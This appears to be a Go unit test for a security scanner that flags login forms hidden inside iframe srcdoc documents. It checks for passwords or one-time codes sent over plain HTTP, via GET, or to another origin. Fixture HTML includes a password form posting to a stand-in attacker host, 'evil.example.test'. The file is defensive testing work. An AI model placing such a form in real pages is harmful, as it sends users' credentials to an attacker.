package formtransport

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Second pass 2026-12-29: a form inside an iframe
// srcdoc document is a real submitting form in a frame
// document; its sensitive fields travel to its action
// exactly as a top-level form's do.
func TestHardening20261229bSrcdocForm(t *testing.T) {
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe srcdoc="<form method=post action=http://evil.example.test/x><input type=password></form>"></iframe>`),
	})
	if e, ok := verdicts(entries)[VerdictSensitiveOverHTTP]; !ok || !e.Loud {
		t.Errorf("srcdoc entries = %+v, want loud sensitive-over-http", entries)
	}
	if e, ok := verdicts(entries)[VerdictCrossOriginSensitive]; !ok || !e.Loud {
		t.Errorf("srcdoc entries = %+v, want loud cross-origin-sensitive", entries)
	}
	// Entity-encoded srcdoc is the same nested document.
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe srcdoc="&lt;form method=&quot;get&quot; action=&quot;/verify&quot;&gt;&lt;input name=&quot;otp&quot; autocomplete=&quot;one-time-code&quot;&gt;&lt;/form&gt;"></iframe>`),
	})
	if e, ok := verdicts(entries)[VerdictSensitiveViaGET]; !ok || !e.Loud {
		t.Errorf("entity srcdoc entries = %+v, want loud sensitive-via-get", entries)
	}
	// Control: a same-origin https POST srcdoc form is the
	// quiet good shape, and iframe fallback text (no
	// srcdoc) is not a form.
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe srcdoc="<form method=post action=/login><input type=password></form>"></iframe>`),
	})
	if _, ok := verdicts(entries)[VerdictHTTPSPost]; !ok {
		t.Errorf("srcdoc https-post control entries = %+v", entries)
	}
	if entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe><form method="post" action="http://evil.example.test/x"><input type="password"></form></iframe>`),
	}); len(entries) != 0 {
		t.Errorf("iframe fallback entries = %+v, want none", entries)
	}
}
